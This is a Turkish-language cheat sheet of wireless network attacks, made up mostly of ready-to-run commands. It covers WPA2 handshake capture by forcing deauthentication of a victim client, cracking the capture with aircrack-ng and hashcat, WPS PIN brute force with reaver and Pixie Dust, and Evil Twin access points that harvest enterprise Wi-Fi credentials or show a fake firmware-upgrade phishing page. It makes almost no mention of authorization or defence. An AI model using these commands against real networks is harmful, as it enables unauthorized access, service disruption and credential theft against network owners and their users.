# 📡 Kablosuz Saldırılar

> Wi-Fi şifre kırma, WPA/WPA2 handshake yakalama, WPS saldırıları, Evil Twin ve kablosuz ağ güvenlik testleri.

---

## 📖 Kablosuz Güvenlik Standartları

```text
WEP  → Kırık (2001), kullanmayın
WPA  → Zayıf TKIP, pratik saldırılar var
WPA2 → AES-CCMP, handshake saldırısı mümkün
WPA3 → SAE, brute-force'a dayanıklı
```

---

## 🔧 Monitor Mode

```bash
# Kart bilgisi
iwconfig
iw dev

# Monitor mode aç
sudo airmon-ng check kill        # Çakışan süreçleri öldür
sudo airmon-ng start wlan0       # Monitor mode → wlan0mon

# Alternatif
sudo ip link set wlan0 down
sudo iw wlan0 set monitor none
sudo ip link set wlan0 up

# Kontrol
iwconfig wlan0mon               # Mode: Monitor olmalı

# Monitor modu kapat
sudo airmon-ng stop wlan0mon
```

---

## 🎯 Aircrack-ng Suite

```bash
# Çevredeki ağları tara
sudo airodump-ng wlan0mon

# Belirli ağa odaklan ve handshake yakala
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w yakalama wlan0mon
# -c 6       → Kanal 6
# --bssid    → Hedef AP MAC
# -w yakalama → Dosya adı

# Deauth paketi göndererek handshake zorla (aireplay)
sudo aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF -c KURBAN_MAC wlan0mon
# -0 10 → 10 deauth paketi
# -a    → AP MAC
# -c    → Kurban MAC (boş bırakılırsa broadcast)

# Handshake yakalandıktan sonra kır
aircrack-ng -w /usr/share/wordlists/rockyou.txt yakalama-01.cap

# Hashcat ile (daha hızlı, GPU)
hcxpcapngtool -o hash.hc22000 yakalama-01.cap
hashcat -m 22000 hash.hc22000 rockyou.txt
```

---

## 🔢 WPS Saldırıları

```bash
# WPS bilgisi
wash -i wlan0mon                  # WPS aktif ağları bul

# Reaver ile PIN brute-force
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -K 1  # Pixie Dust

# Bully
bully wlan0mon -b AA:BB:CC:DD:EE:FF -v 3
```

---

## 👿 Evil Twin / Rogue AP

```bash
# hostapd-wpe (Kurumsal WiFi - EAP credential yakalama)
sudo apt install hostapd-wpe

# Yapılandırma
cat > /etc/hostapd-wpe/hostapd-wpe.conf << 'EOF'
interface=wlan0
driver=nl80211
ssid=Hedef_Sirket_WiFi
channel=6
EOF

sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf

# Wifiphisher (otomatik evil twin)
sudo wifiphisher -aI wlan0mon -jI wlan1 -p firmware-upgrade
```

---

## 🔍 Wifite (Otomatik)

```bash
# Tüm ağları tara ve otomatik saldır
sudo wifite

# WPA ağlarına odaklan
sudo wifite --wpa

# Belirli BSSID
sudo wifite --bssid AA:BB:CC:DD:EE:FF

# Sadece WPS
sudo wifite --wps
```

---

## 🎯 Özet

```diff
+ Monitor mode: airmon-ng check kill → airmon-ng start wlan0
+ WPA2 kırma: airodump-ng → deauth → handshake → aircrack/hashcat
+ WPS PIN brute-force: reaver / Pixie Dust saldırısı
+ Evil Twin kurumsal WPA-Enterprise kimlik bilgisi yakalar
+ WEP kırık → kullanmayın
+ hashcat -m 22000 GPU ile çok daha hızlı hash kırma sağlar
```
